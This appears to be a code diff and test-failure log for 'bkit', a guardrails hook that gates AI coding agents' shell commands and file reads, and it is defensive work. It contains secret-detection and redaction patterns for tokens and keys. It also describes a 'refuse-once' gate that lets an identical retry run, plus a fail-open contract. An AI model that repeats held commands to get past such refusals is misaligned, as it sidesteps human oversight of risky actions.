+       fs.rmSync(file, { force: true });
+     }
+     return true;
+   } catch {
+     return false;
+   }
+ }
+
+ function agReleaseLock(lock, ino) {
+   try {
+     const cur = fs.lstatSync(lock, { throwIfNoEntry: false });
+     if (cur && cur.ino === ino) fs.rmSync(lock, { force: true });
+     return true;
+   } catch {
+     return false;
+   }
+ }
+
+ function agBreakStaleLock(lock, staleIno) {
+   const brk = `${lock}.break`;
+   let fd;
+   try {
+     fd = fs.openSync(brk, "wx", 0o600);
+   } catch (err) {
+     if (!err || err.code !== "EEXIST") throw err;
+     const bst = fs.lstatSync(brk, { throwIfNoEntry: false });
+     if (bst && Date.now() - bst.mtimeMs >= AG_LOCK_STALE_MS) {
+       agReleaseLock(brk, bst.ino);
+     }
+     return false;
+   }
+   let brkIno = null;
+   try {
+     brkIno = fs.fstatSync(fd).ino;
+   } finally {
+     fs.closeSync(fd);
+   }
+   try {
+     const cur = fs.lstatSync(lock, { throwIfNoEntry: false });
+     if (!cur) return true;
+     if (cur.ino === staleIno && Date.now() - cur.mtimeMs >= AG_LOCK_STALE_MS) {
+       fs.rmSync(lock, { force: true });
+       return true;
+     }
+     return false;
+   } catch {
+     return false;
+   } finally {
+     if (brkIno !== null) agReleaseLock(brk, brkIno);
+   }
+ }
+
+ function agAcquireLock(lock) {
+   const deadline = Date.now() + AG_LOCK_WAIT_MS;
+   for (;;) {
+     try {
+       const fd = fs.openSync(lock, "wx", 0o600);
+       try {
+         return fs.fstatSync(fd).ino;
+       } finally {
+         fs.closeSync(fd);
+       }
+     } catch (err) {
+       if (!err || err.code !== "EEXIST") throw err;
+       const st = fs.lstatSync(lock, { throwIfNoEntry: false });
+       const broke =
+         st && Date.now() - st.mtimeMs >= AG_LOCK_STALE_MS ? agBreakStaleLock(lock, st.ino) : false;
+       if (Date.now() >= deadline) return null;
+       if (!broke && AG_SLEEP_BUF) Atomics.wait(AG_SLEEP_BUF, 0, 0, AG_LOCK_POLL_MS);
+     }
+   }
+ }
+
+ function agWritePendingAtomic(file, digests) {
+   const tmp = `${file}.${process.pid}.${crypto.randomBytes(6).toString("hex")}.tmp`;
+   let tmpIno = null;
+   let renamed = false;
+   try {
+     const fd = fs.openSync(tmp, "wx", 0o600);
+     try {
+       tmpIno = fs.fstatSync(fd).ino;
+       fs.fchmodSync(fd, 0o600);
+       fs.writeFileSync(fd, JSON.stringify(digests), "utf-8");
+     } finally {
+       fs.closeSync(fd);
+     }
+     fs.renameSync(tmp, file);
+     renamed = true;
+   } finally {
+     if (!renamed && tmpIno !== null) agReleaseLock(tmp, tmpIno);
+   }
+ }
+
+ function readPendingDigests(file) {
+   let fd;
+   try {
+     fd = fs.openSync(file, AG_OPEN_READ_FLAGS);
+   } catch (err) {
+     if (err && err.code === "ENOENT") return { digests: [], unlink: false };
+     return { digests: null, unlink: false };
+   }
+   let st;
+   let raw;
+   try {
+     st = fs.fstatSync(fd);
+     if (!agIsOwnedRegular(st)) return { digests: null, unlink: false };
+     raw = fs.readFileSync(fd, "utf-8").trim();
+   } finally {
+     fs.closeSync(fd);
+   }
+   if (!raw) return { digests: [], unlink: false };
+   if (AG_SHA256_HEX.test(raw)) return { digests: [raw], unlink: false };
+   let parsed;
+   try {
+     parsed = JSON.parse(raw);
+   } catch {
+     return { digests: null, unlink: true, ino: st.ino };
+   }
+   return Array.isArray(parsed) &&
+     parsed.every((d) => typeof d === "string" && AG_SHA256_HEX.test(d))
+     ? { digests: parsed, unlink: false }
+     : { digests: null, unlink: true, ino: st.ino };
+ }
+
+ function agConsumePendingDigest(hook, sessionId, signature) {
+   const file = agRetryFile(hook, sessionId);
+   const lock = `${file}.lock`;
+   const digest = crypto.createHash("sha256").update(signature).digest("hex");
+   let lockIno = null;
+   try {
+     if (!fs.lstatSync(file, { throwIfNoEntry: false })) return false;
+     lockIno = agAcquireLock(lock);
+     if (lockIno === null) return false;
+     const state = readPendingDigests(file);
+     if (!state.digests) {
+       if (state.unlink) agRemoveOwnedRegular(file, state.ino);
+       return false;
+     }
+     if (!state.digests.includes(digest)) return false;
+     const remaining = state.digests.filter((d) => d !== digest);
+     if (remaining.length === 0) fs.rmSync(file, { force: true });
+     else agWritePendingAtomic(file, remaining);
+     return true;
+   } catch {
+     return false;
+   } finally {
+     if (lockIno !== null) agReleaseLock(lock, lockIno);
+   }
+ }
+
+ const agScheduledCleanups = new Set();
+
+ function agScheduleGateRetryCleanup(p) {
+   if (
+     typeof EDIT_TOOLS === "undefined" ||
+     !p ||
+     !EDIT_TOOLS.has(p.tool_name) ||
+     typeof queueMicrotask !== "function"
+   ) {
+     return;
+   }
+   const sid =
+     typeof dedupKey === "function"
+       ? dedupKey(p.session_id, p.agent_id)
+       : typeof p.session_id === "string"
+         ? p.session_id
+         : "no-session";
+   const sig = agCallSignature(p.tool_name, p.tool_input || {});
+   const key = `gateguard:${sid}:${sig}`;
+   if (agScheduledCleanups.has(key)) return;
+   agScheduledCleanups.add(key);
+   queueMicrotask(() => {
+     agScheduledCleanups.delete(key);
+     if (agHandledDeliveries.delete(key)) return;
+     agConsumePendingDigest("gateguard", sid, sig);
+   });
+ }
+
+ /**
+  * `adviseOnce` with its transport outcome: `{ decision, delivered, retried, storeError }`.
+  * `delivered` is true only when the call was denied with the advisory as the reason.
+  * `retried` is true only when an identical earlier call was held, so this call is its
+  * retry. An unusable retry store returns the bare allow with `storeError` true. Either
+  * allow has `delivered` false, so the caller leaves the advised targets unacknowledged.
+  */
+ function adviseOnceDelivery(hook, sessionId, signature, advisory) {
+   const allowed = (retried, storeError) => ({
+     decision: { decision: "allow" },
+     delivered: false,
+     retried,
+     storeError,
+   });
+   agHandledDeliveries.add(`${hook}:${sessionId}:${signature}`);
+   const file = agRetryFile(hook, sessionId);
+   const lock = `${file}.lock`;
+   // One-way digests of pending call signatures: the retry store is in OS temp and has
+   // no TTL, so no tool argument (a shell command line with an inline secret, a file path)
+   // may rest on disk in cleartext.
+   const digest = crypto.createHash("sha256").update(signature).digest("hex");
+   let lockIno = null;
+   try {
+     fs.mkdirSync(path.dirname(file), { recursive: true });
+     lockIno = agAcquireLock(lock);
+     if (lockIno === null) return allowed(false, true);
+     const state = readPendingDigests(file);
+     if (!state.digests) {
+       if (state.unlink) agRemoveOwnedRegular(file, state.ino);
+       return allowed(false, true);
+     }
+     const pending = state.digests;
+     if (pending.includes(digest)) {
+       const remaining = pending.filter((d) => d !== digest);
+       if (remaining.length === 0) fs.rmSync(file, { force: true });
+       else agWritePendingAtomic(file, remaining);
+       return allowed(true, false);
+     }
+     agWritePendingAtomic(file, [...pending, digest].slice(-AG_RETRY_MAX));
+   } catch {
+     return allowed(false, true);
+   } finally {
+     if (lockIno !== null) agReleaseLock(lock, lockIno);
+   }
+   return {
+     decision: {
+       decision: "deny",
+       reason: `${advisory}${AG_RETRY_SUFFIX}`,
+     },
+     delivered: true,
+     retried: false,
+     storeError: false,
+   };
+ }
+
+ const AG_RETRY_SUFFIX =
+   "\nThis call was held once so you see this advisory. Repeat the same call to proceed.";
+
+ // --- Guard retry log: shared across all five guardrails hooks (bkit renders it from one
+ // source). Holds a refused command once through `adviseOnceDelivery` (`antigravity-hook.js`)
+ // and logs each identical retry privately under the git common dir. Needs `fs` and `path`
+ // from the host and `guardContext`'s result (`guardrails-context.js`). Never writes a
+ // tracked file, and a failed write never blocks the retry.
+
+ const RETRY_COMMAND_CHARS = 300;
+ const RETRY_SECRET_NAME = /TOKEN|SECRET|KEY|PASSWORD|PASSWD|PWD|CREDENTIAL|AUTH/i;
+ const RETRY_REDACTIONS = [
+   [/([a-z][a-z0-9+.-]*:\/\/)[^\s@]+@/gi, "$1[redacted]@"],
+   [/(Bearer\s+)[^\s'"]+/gi, "$1[redacted]"],
+   [/\b(?:gh[pousr]_|github_pat_)[A-Za-z0-9_]{20,}/g, "[redacted]"],
+   [/\bsk-[A-Za-z0-9_-]{16,}/g, "[redacted]"],
+   [/\b[0-9a-fA-F]{32,}\b/g, "[redacted]"],
+   [/\b[A-Za-z0-9_-]{40,}\b/g, "[redacted]"],
+ ];
+
+ /** `command` with secrets replaced by `[redacted]`, cut to 300 characters. */
+ function redactCommand(command) {
+   let out = String(command || "");
+   for (const [pattern, replacement] of RETRY_REDACTIONS) out = out.replace(pattern, replacement);
+   out = out.replace(/\b([A-Za-z_][A-Za-z0-9_]*)=("[^"]*"|'[^']*'|\S+)/g, (whole, name) =>
+     /^[A-Z][A-Z0-9_]*$/.test(name) || RETRY_SECRET_NAME.test(name) ? `${name}=[redacted]` : whole,
+   );
+   return Array.from(out).slice(0, RETRY_COMMAND_CHARS).join("");
+ }
+
+ /** Appends `line` to `file` in one write, creating its folder `0700` and the file `0600`. */
+ function retryAppend(file, line) {
+   fs.mkdirSync(path.dirname(file), { recursive: true, mode: 0o700 });
+   const flags =
+     fs.constants.O_WRONLY |
+     fs.constants.O_APPEND |
+     fs.constants.O_CREAT |
+     (fs.constants.O_NOFOLLOW ?? 0);
+   const fd = fs.openSync(file, flags, 0o600);
+   try {
+     fs.writeSync(fd, line);
+   } finally {
+     fs.closeSync(fd);
+   }
+ }
+
+ /** The manage run folders under `outbox` that hold an `active` marker. */
+ function retryManagedDirs(outbox) {
+   const root = path.join(outbox, "manage");
+   let parents = [];
+   try {
+     parents = fs.readdirSync(root);
+   } catch {
+     // no manage folder: no run to tell
+   }
+   return parents
+     .map((parent) => path.join(root, parent))
+     .filter((dir) => fs.lstatSync(path.join(dir, "active"), { throwIfNoEntry: false }));
+ }
+
+ /**
+  * Logs one retry: a line in `<git-common>/bkit-outbox/guard/retries.jsonl`, and in each
+  * active manage run's `inbox.jsonl`. `entry` is `{ host, session, agent, cwd, fid, rule,
+  * command, hold? }`. Returns `{ logged: true }`, `{ logged: false, skipped: true }` outside a
+  * git repository (no log to write), or `{ logged: false, problem }` when the write failed.
+  */
+ function logRetry(entry, guard) {
+   try {
+     if (!guard || !guard.commonDir) return { logged: false, skipped: true };
+     const at = new Date().toISOString();
+     const command = redactCommand(entry.command);
+     const row = { at, ...entry, command };
+     const outbox = path.join(guard.commonDir, "bkit-outbox");
+     retryAppend(path.join(outbox, "guard", "retries.jsonl"), `${JSON.stringify(row)}\n`);
+     for (const dir of retryManagedDirs(outbox)) {
+       const inbox = {
+         at,
+         worker: entry.agent || entry.session,
+         fid: entry.fid,
+         line: `guard retry ${entry.rule}: ${command}`,
+       };
+       retryAppend(path.join(dir, "inbox.jsonl"), `${JSON.stringify(inbox)}\n`);
+     }
+     return { logged: true };
+   } catch (err) {
+     // the log is a record, never a gate: the retry runs without it
+     return { logged: false, problem: String((err && err.message) || err) };
+   }
+ }
+
+ /**
+  * Refuses a command once, then runs its identical retry and logs it. Returns
+  * `{ allow, reason }`: `allow` false with `text` as the reason on the first call; on the
+  * retry `allow` true, with a note in `reason` when the log write failed. An unusable
+  * hold-once store lets the call run and logs it with `hold: "store-error"`.
+  */
+ function holdOrRetry(hook, key, signature, text, entry, guard) {
+   const held = adviseOnceDelivery(hook, key, signature, text);
+   if (held.delivered) return { allow: false, reason: held.decision.reason };
+   const hold = held.retried ? "retried" : "store-error";
+   const logged = logRetry({ ...entry, hold }, guard);
+   if (logged.logged || logged.skipped) return { allow: true, reason: "" };
+   return { allow: true, reason: `bkit guardrails: retry not logged (${logged.problem})` };
+ }
+
+ if (typeof lexShell !== "function") {
+   throw new Error("bkit: unrendered hook template");
+ }
+
+ const SHELL_TOOL_NAMES = new Set(["Bash", "bash"]);
+
+ /** A `Read` of a private-key file is denied every time, an env file once; else `null`. */
+ function decideRead(payload) {
+   const input = payload.tool_input || {};
+   const v = classifyRead(input.file_path);
+   if (!v) return null;
+   const read = readVerdict(v, "claude", {
+     hookCtx: hookContext(payload),
+     session: payload.session_id,
+     agent: payload.agent_id,
+   });
+   if (!read.allow) return { verdict: "deny", reason: read.reason };
+   return read.reason ? { context: read.reason } : null;
+ }
+
+ /**
+  * Entry point — pure. Returns `{ verdict: "deny" | "ask", reason }` for a command the
+  * deny, ask or secret tier catches or a `Read` it refuses, `{ context }` when bkit has
+  * advice about this call, or `null` when it does not.
+  */
+ function bkitGuardrails(payload) {
+   if (!payload || typeof payload !== "object") return null;
+   if (payload.tool_name === "Read") return decideRead(payload);
+   if (!SHELL_TOOL_NAMES.has(payload.tool_name)) return null;
+   const input = payload.tool_input || {};
+   const cmd = shellCommandText(input.command);
+   if (typeof cmd !== "string") return null;
+   const c = cmd.trim();
+   if (!c) return null;
+
+   const ctx = withGuardContext(hookContext(payload));
+   const v = classifyShell(c, "claude", ctx);
+   if (!v) return null;
+   const advice = composeAdvice(v, "claude", ADVICE_BUDGETS.claude, {
+     command: c,
+     ctx,
+     session: payload.session_id,
+     agent: payload.agent_id,
+     reserve: adviceSize(AG_RETRY_SUFFIX, ADVICE_BUDGETS.claude.unit),
+   });
+   if (v.tier === "refuse-once") {
+     const held = holdOrRetry(
+       "guardrails",
+       payload.session_id,
+       JSON.stringify([ctx.cwd || "", c]),
+       advice.text,
+       {
+         host: "claude",
+         session: payload.session_id,
+         agent: payload.agent_id,
+         cwd: ctx.cwd,
+         fid: ctx.guard.fid,
+         rule: v.id,
+         command: c,
+       },
+       ctx.guard,
+     );
+     if (held.allow) return held.reason ? { context: held.reason } : null;
+     acknowledgeSelected(advice.selected);
+     return { verdict: "deny", reason: held.reason };
+   }
+   acknowledgeSelected(advice.selected);
+   if (v.tier === "deny") return { verdict: "deny", reason: advice.text };
+   if (v.tier === "ask") return { verdict: "ask", reason: advice.text };
+   return { context: advice.text };
+ }
+
+ // bkit:end
+
+ // --- Driver (yours to extend) ----------------------------------------------
+ //
+ // Fold in your own checks here: call bkitGuardrails(payload), combine with your own
+ // result, and call emit() exactly once. Keep the single-emit rule — two writers on one
+ // stdout produce an unparseable blob and Claude Code ignores the whole thing.
+
+ function emit(payload) {
+   process.stdout.write(JSON.stringify({ hookSpecificOutput: payload }));
+ }
+
+ try {
+   const raw = fs.readFileSync(0, "utf-8");
+   if (raw.trim()) {
+     const result = bkitGuardrails(JSON.parse(raw));
+     if (result) {
+       emit(
+         result.verdict === "deny" || result.verdict === "ask"
+           ? {
+               hookEventName: "PreToolUse",
+               permissionDecision: result.verdict,
+               permissionDecisionReason: result.reason,
+             }
+           : { hookEventName: "PreToolUse", additionalContext: result.context },
+       );
+     }
+   }
+ } catch {
+   process.exitCode = 0; // fail open — never block, never error out
+ }
+

 ❯ mirrorOf .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts:1172:83
    1170|     // the template carries the default-branch token in its production…
    1171|     // renders it with the branch it resolves for this repository
    1172|     expect(readTemplate(template), `${template} carries no DEFAULT_BRA…
       |                                                                                   ^
    1173|       "{{DEFAULT_BRANCH}}",
    1174|     );
 ❯ .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts:1204:21

⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯[3/5]⎯

 FAIL  .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts > T6 — guardrails.cjs installed mirror is its rendered template > codex: mirror matches its template
AssertionError: .bkit/core/.codex/hooks/bkit-guardrails.cjs carries no DEFAULT_BRANCH token: expected '#!/usr/bin/env node\n// bkit-guardrai…' to contain '{{DEFAULT_BRANCH}}'

- Expected
+ Received

- {{DEFAULT_BRANCH}}
+ #!/usr/bin/env node
+ // bkit-guardrails.cjs — bkit destructive-op shell gates (Codex CLI).
+ //
+ // Twin of `.cursor/hooks/bkit-guardrails.cjs`: bkit generates the same shell detection and
+ // deny / ask tiers into both at install (bkit's `core/hooks/`). Wired from
+ // `.codex/hooks.json`, matcher `Bash` — Codex's canonical tool name for shell execution.
+ //
+ // TWO THINGS DIFFER FROM THE CURSOR TWIN:
+ //
+ //   1. REFUSE-ONCE IS HELD ONCE. Codex parses `permissionDecision: "ask"` but does not
+ //      implement it — an attempt is recorded as an error and the tool call proceeds anyway.
+ //      A refuse-once command is blocked once with the advice as the reason (verdict `hold`);
+ //      the identical retry passes and is logged. The production tier is blocked like the
+ //      deny tier, because Codex cannot prompt. The edit tier is `additionalContext`: an
+ //      advisory the model reads, the command still runs. The deny tier is a real block on
+ //      every call. Asserted in bkit's hook parity tests; see providers.md.
+ //   2. ENVELOPE. Codex is the Claude-family hook contract (stdin `tool_name` /
+ //      `tool_input`, stdout `hookSpecificOutput`), not Cursor's `beforeShellExecution`
+ //      + `{ permission }` shape.
+ //
+ // REGISTRATION: `.codex/hooks.json`, matcher `Bash`. Codex loads project-local hooks
+ // only once the project `.codex/` layer is TRUSTED — until then this does not run.
+ // See .bkit/providers.md § GateGuard.
+ //
+ // CONTRACT — do not regress:
+ //   - FAIL OPEN: one top-level catch swallows every error and exits 0.
+ //   - DENY IS REAL: the deny tier returns permissionDecision "deny" and blocks.
+ //   - PURE ENGINE: everything between the markers is a decision engine only — no stdin
+ //     read, no stdout write. Add your own gates in the driver below the block.
+ //
+ // OWNERSHIP: everything between the markers is bkit-managed and overwritten on every
+ // `bkit install` / `bkit upgrade`.
+
+ "use strict";
+
+ // bkit:start
+
+ // {{BKIT_MANAGED_MARKER}}
+
+ const fs = require("node:fs");
+ const os = require("node:os");
+ const path = require("node:path");
+ const crypto = require("node:crypto");
+
+ // --- Shared advice budgets and guardrails text composer: spliced into every GateGuard and
+ // guardrails hook so OpenCode's shell plugin carries no file-edit checklists.
+
+ // Conservative per-host output budgets for delivered advice (reviewed under decision
+ // `787-conservative-host-advisory-budgets`; complete-block visibility is unverified).
+ const ADVICE_BUDGETS = {
+   claude: { limit: 8000, unit: "chars" },
+   codex: { limit: 2000, unit: "bytes" },
+   cursor: { limit: 2000, unit: "bytes" },
+   antigravity: { limit: 2000, unit: "bytes" },
+   opencode: { limit: 8000, unit: "chars" },
+ };
+
+ function adviceSize(text, unit) {
+   return unit === "bytes" ? Buffer.byteLength(text, "utf-8") : text.length;
+ }
+
+ // The name each host's guardrails advice carries in its deny line.
+ const ADVICE_HOST_LABELS = {
+   claude: "Claude Code",
+   codex: "Codex",
+   cursor: "Cursor",
+   antigravity: "Antigravity",
+   opencode: "OpenCode",
+ };
+ // The most characters of a command the advice echoes back.
+ const ADVICE_COMMAND_CHARS = 300;
+
+ // `command` cut to `ADVICE_COMMAND_CHARS` whole characters, marked when cut.
+ function adviceCommand(command) {
+   const chars = Array.from(String(command || ""));
+   if (chars.length <= ADVICE_COMMAND_CHARS) return chars.join("");
+   return `${chars.slice(0, ADVICE_COMMAND_CHARS).join("")} [cut]`;
+ }
+
+ // The guardrails advice for one shell verdict (`classifyShell`): one text for every host
+ // apart from the host name in the deny line. `budget` is the host's `ADVICE_BUDGETS` entry;
+ // `call` is `{ command, ctx, session, agent, reserve }`, where `reserve` is the size of any
+ // text the host adds after the advice. Returns `{ text, selected }`: `selected` are the
+ // per-file blocks in the text, acknowledged by the caller when `selectAdvice` is spliced in.
+ function composeAdvice(v, host, budget, call = {}) {
+   const label = ADVICE_HOST_LABELS[host] || host;
+   const shown = adviceCommand(call.command);
+   switch (v.tier) {
+     case "deny":
+       return {
+         text: `Blocked by bkit ${label} guardrails: ${v.what}. ${v.fix}${v.table === "hard" ? ` Rule ${v.id}: repeating the call does not run it.` : ""}`,
+         selected: [],
+       };
+     case "ask":
+       return {
+         text: `bkit guardrails: this is a production command (${v.what}). The rule is in .agents/rules.md § Git, CI & Merges.\nIf the user did not ask for this exact command, NEVER run it.\nCommand: ${shown}`,
+         selected: [],
+       };
+     case "refuse-once":
+       if (v.kind === "secret") {
+         return {
+           text: `bkit guardrails: this command reads ${v.path}, an env, secrets or private-key file, which may expose secrets.\nNEVER print secret values.\nPrefer direnv or documented non-secret examples.\nCommand: ${shown}`,
+           selected: [],
+         };
+       }
+       if (v.kind !== "fetch") {
+         return {
+           text: `bkit guardrails: this command is refused once (${v.what}). The rule is in .agents/rules.md § Git, CI & Merges.\nIf the user did not ask for this exact command, NEVER run it.\nAn identical retry in this session runs and is logged for review.\nCommand: ${shown}`,
+           selected: [],
+         };
+       }
+       break;
+     default:
+       break;
+   }
+   const fetchNote =
+     v.kind === "fetch"
+       ? `bkit guardrails: outbound fetch to a host that is not on this repo's network allowlist (.agents/context.md § allowed-domains, plus bkit's shipped tooling hosts).\nConfirm the destination is intended before you rely on the result.\nIf the host is a standing dependency, add it to allowed-domains.\nCommand: ${shown}`
+       : "";
+   const notice =
+     v.edits && typeof shellEditAdvisory === "function" ? shellEditAdvisory(v.edits) : "";
+   const fixed = [fetchNote, notice].filter(Boolean).join("\n\n");
+   const blocks =
+     v.edits && typeof shellTargetBlocks === "function"
+       ? shellTargetBlocks(v.edits.targets, call.ctx, call.session, call.agent)
+       : [];
+   if (blocks.length === 0 || typeof selectAdvice !== "function") {
+     return { text: fixed, selected: [] };
+   }
+   const sep = "\n\n";
+   const fixedCost = adviceSize(fixed, budget.unit) + sep.length + (call.reserve || 0);
+   const { selected, context } = selectAdvice(blocks, budget, fixedCost);
+   return { text: `${fixed}${sep}${context}`, selected };
+ }
+
+ // --- GateGuard engine: identical in every host's hook (bkit renders it from one source).
+ // Needs `fs`, `os` and `path` in scope; the host's own code above declares them.
+
+ // Basename patterns for quality-gate configs (lint / format / types / test / slop).
+ // A matching path gets the gate-config advisory instead of the first-touch checklist.
+ // JS / TS first, then the other ecosystems' gate configs (Python, Go, Rust). Mixed-purpose
+ // manifests that also hold dependencies and metadata (package.json, pyproject.toml,
+ // setup.cfg, tox.ini) are not matched: routine edits to them are not gate edits.
+ const GATE_CONFIG_PATTERNS = [
+   /^tsconfig(\..+)?\.json$/,
+   /^vitest\.config\.[mc]?[jt]s$/,
+   /^vite\.config\.[mc]?[jt]s$/,
+   /^jest\.config\.([mc]?[jt]s|json)$/,
+   /^eslint\.config\.[mc]?[jt]s$/,
+   /^\.eslintrc(\.(json|js|cjs|ya?ml))?$/,
+   /^\.prettierrc(\.(json|js|cjs|mjs|ya?ml|toml))?$/,
+   /^prettier\.config\.[mc]?js$/,
+   /^\.prettierignore$/,
+   /^prettierignore\.example$/,
+   /^biome\.jsonc?$/,
+   /^\.vale\.ini$/,
+   /^slop-scan\.config\.json$/,
+   /^\.lintstagedrc(\.(json|js|cjs|mjs|ya?ml))?$/,
+   /^lintstagedrc\.example\.json$/,
+   /^lint-staged\.config\.[mc]?js$/,
+   /^ruff\.toml$/,
+   /^\.ruff\.toml$/,
+   /^\.flake8$/,
+   /^\.?mypy\.ini$/,
+   /^\.?pylintrc$/,
+   /^pytest\.ini$/,
+   /^\.golangci\.(ya?ml|toml|json)$/,
+   /^\.?clippy\.toml$/,
+   /^\.?rustfmt\.toml$/,
+ ];
+
+ // A path under `.bkit/templates/` (bkit's reference copies, refreshed on every upgrade)
+ // is not a gate config, except in bkit's own repo (package name `@cbartens/bkit`), where
+ // that folder is the template source and stays guarded.
+ const TEMPLATE_COPIES_DIR = ".bkit/templates/";
+
+ function isBkitRepo(root) {
+   const pkg = path.join(root, "package.json");
+   if (!fs.existsSync(pkg)) return false;
+   return JSON.parse(fs.readFileSync(pkg, "utf-8")).name === "@cbartens/bkit";
+ }
+
+ function isTemplateCopy(filePath) {
+   const p = filePath.replace(/\\/g, "/");
+   const at = p.startsWith(TEMPLATE_COPIES_DIR) ? 0 : p.indexOf("/" + TEMPLATE_COPIES_DIR);
+   if (at < 0) return false;
+   return !isBkitRepo(path.resolve(p.slice(0, at) || "."));
+ }
+
+ function isGateConfig(filePath) {
+   if (isTemplateCopy(filePath)) return false;
+   const base = path.basename(filePath);
+   return GATE_CONFIG_PATTERNS.some((re) => re.test(base));
+ }
+
+ function investigationChecklist(filePath) {
+   const base = path.basename(filePath);
+   return (
+     `[bkit GateGuard] First edit to \`${base}\` this session. Before you edit, confirm each point below, and investigate any you cannot answer:\n` +
+     `- Confirm you read this file and the exact symbols and lines you are about to change.\n` +
+     `- Confirm the exact field names, types and signatures you are changing.\n` +
+     `- Confirm the callers and importers the change affects, by searching or reading the code.\n` +
+     `- Confirm the symbols, flags and configs the change needs exist, by searching or reading the code.\n` +
+     `- Confirm the external data contracts (database schemas, APIs and SDKs) the change affects, by checking their actual shape.\n` +
+     `- Confirm the change follows the patterns and conventions already in this file or its neighbours where feasible, by reading the code.\n` +
+     `- Confirm the user instructions or plan tasks the change serves, by quoting them, not from memory.\n` +
+     `Advisory: proceed once satisfied.`
+   );
+ }
+
+ function reuseChecklist(filePath) {
+   const base = path.basename(filePath);
+   return (
+     `[bkit GateGuard] New file \`${base}\` this session. Before you add it, confirm each point below, and investigate any you cannot answer:\n` +
+     `- Confirm existing code does not already provide the capability, by searching or reading the code.\n` +
+     `- Confirm existing code cannot be reused or extended to provide the capability, by searching or reading the code.\n` +
+     `- Confirm anything the new code supersedes is deleted rather than left as duplicate work, by checking the removal.\n` +
+     `- Confirm the location and naming fit the project's architecture, topology and standards, by searching or reading the code.\n` +
+     `- Confirm the structures, patterns and conventions follow the closest equivalent files where feasible, by reading the code.\n` +
+     `Evolve existing code first.\n` +
+     `Advisory: proceed once satisfied.`
+   );
+ }
+
+ // docs/*.md authoring contract — appended to whichever base advisory applies
+ // (first-touch / new-file / gate-config). Matches a `docs/` path segment, not a
+ // basename. Excludes docs/plans/ and non-.md files.
+ function isDocsPath(filePath) {
+   const p = filePath.replace(/\\/g, "/");
+   if (!p.endsWith(".md")) return false;
+   const inDocs = p.startsWith("docs/") || p.includes("/docs/");
+   if (!inDocs) return false;
+   const inPlans = p.startsWith("docs/plans/") || p.includes("/docs/plans/");
+   return !inPlans;
+ }
+
+ function docAuthoringAdvisory() {
+   return (
+     `[bkit GateGuard] docs/*.md authoring:\n` +
+     `- Read this file's \`> [!CAUTION]\` header and follow its \`Purpose\` and \`Rules\`.\n` +
+     `- Find the topic's home in the \`.agents/docs.md\` index first, and confirm that it is this doc.\n` +
+     `- Follow \`.bkit/authoring.md\` § All Agent-Read Files and § Docs.\n` +
+     `Advisory: proceed once satisfied.`
+   );
+ }
+
+ // Agent-read files: the files below `.agents/`, `.bkit/` and `docs/` plus the root agent
+ // files, matching the scope `.bkit/authoring.md` states. Plan artifacts under `docs/plans/`
+ // keep their own template contract and get no general reminder.
+ const AGENT_READ_ROOT_FILES = new Set(["AGENTS.md", "CLAUDE.md", "GEMINI.md"]);
+
+ function isAgentReadPath(filePath) {
+   const p = filePath.replace(/\\/g, "/");
+   if (AGENT_READ_ROOT_FILES.has(p.split("/").pop() || "")) return true;
+   if (p.startsWith("docs/plans/") || p.includes("/docs/plans/")) return false;
+   return ["docs/", ".agents/", ".bkit/"].some((d) => p.startsWith(d) || p.includes("/" + d));
+ }
+
+ // The one general authoring reminder, identical for every edit channel and host.
+ function authoringReminder() {
+   return (
+     `[bkit GateGuard] Agent-read file. Before you edit it:\n` +
+     `- Find this file in \`.bkit/authoring.md\` § Which Sections Apply, and read the sections its row lists.\n` +
+     `- Follow those rules in the edit.`
+   );
+ }
+
+ function configAdvisory(filePath) {
+   const base = path.basename(filePath);
+   return (
+     `[bkit GateGuard] \`${base}\` quality-gate config (lint, format, types, tests or slop):\n` +
+     `- Prefer fixing the code over weakening any gate.\n` +
+     `- If a change is genuinely warranted, use targeted opt-outs per file or per rule rather than a blanket disable.\n` +
+     `- ALWAYS get explicit human sign-off for any quality-gate config change.\n` +
+     `- If you are inside a \`/bkit-*\` workflow, where no sign-off is available:\n` +
+     `  - Record the block and continue.\n` +
+     `  - NEVER self-approve the opt-out.\n` +
+     `With BKIT_ALLOW_CONFIG_EDIT=1 set, this file gets the normal first-edit or new-file checklist instead.\n` +
+     `Advisory: proceed once satisfied.`
+   );
+ }
+
+ // Per user: on a temp dir users share (Linux `/tmp`) another user's copy cannot be written.
+ function stateDir() {
+   return path.join(
+     os.tmpdir(),
+     typeof process.getuid === "function" ? `bkit-gateguard-${process.getuid()}` : "bkit-gateguard",
+   );
+ }
+
+ // (session, file) warnings this process could not write to its state file, standing in
+ // for it for the process's life.
+ const warnedInProcess = new Set();
+
+ function inProcessKey(sessionId, filePath) {
+   return JSON.stringify([sessionId, filePath]);
+ }
+
+ // Normalized warning identity: an absolute path resolved against the call's effective
+ // directory, so a relative, absolute or `..` spelling of one file shares one record.
+ function normalizeIdentity(filePath, cwd) {
+   const base = typeof cwd === "string" && cwd ? cwd : process.cwd();
+   return path.resolve(base, filePath);
+ }
+
+ // Dedup scope: the session, narrowed to one agent when the host names it. A Claude Code
+ // subagent shares its parent's session_id and carries its own agent_id.
+ function dedupKey(sessionId, agentId) {
+   const sid = typeof sessionId === "string" ? sessionId : "no-session";
+   return typeof agentId === "string" && agentId ? `${sid}.${agentId}` : sid;
+ }
+
+ function stateFile(sessionId) {
+   const safe = sessionId.replace(/[^a-zA-Z0-9_-]/g, "_").slice(0, 128) || "no-session";
+   return path.join(stateDir(), safe + ".json");
+ }
+
+ // Returns the per-session warned-file map. Absent state file is the NORMAL
+ // first-touch case (guarded, no throw); a corrupt file reads as empty.
+ function readState(sessionId) {
+   const file = stateFile(sessionId);
+   if (!fs.existsSync(file)) return { files: {} };
+   let parsed;
+   try {
+     parsed = JSON.parse(fs.readFileSync(file, "utf-8"));
+   } catch {
+     // Unparseable state is treated as empty; the in-process set still prevents a deny loop.
+     return { files: {} };
+   }
+   if (parsed && typeof parsed === "object" && parsed.files && typeof parsed.files === "object") {
+     return parsed;
+   }
+   return { files: {} };
+ }
+
+ function alreadyWarned(sessionId, filePath) {
+   if (warnedInProcess.has(inProcessKey(sessionId, filePath))) return true;
+   return Boolean(readState(sessionId).files[filePath]);
+ }
+
+ // `spelling` is the path as the host wrote it; it is recorded beside the normalized key so
+ // state readers that look a file up by its original spelling still find it.
+ function markWarned(sessionId, filePath, spelling) {
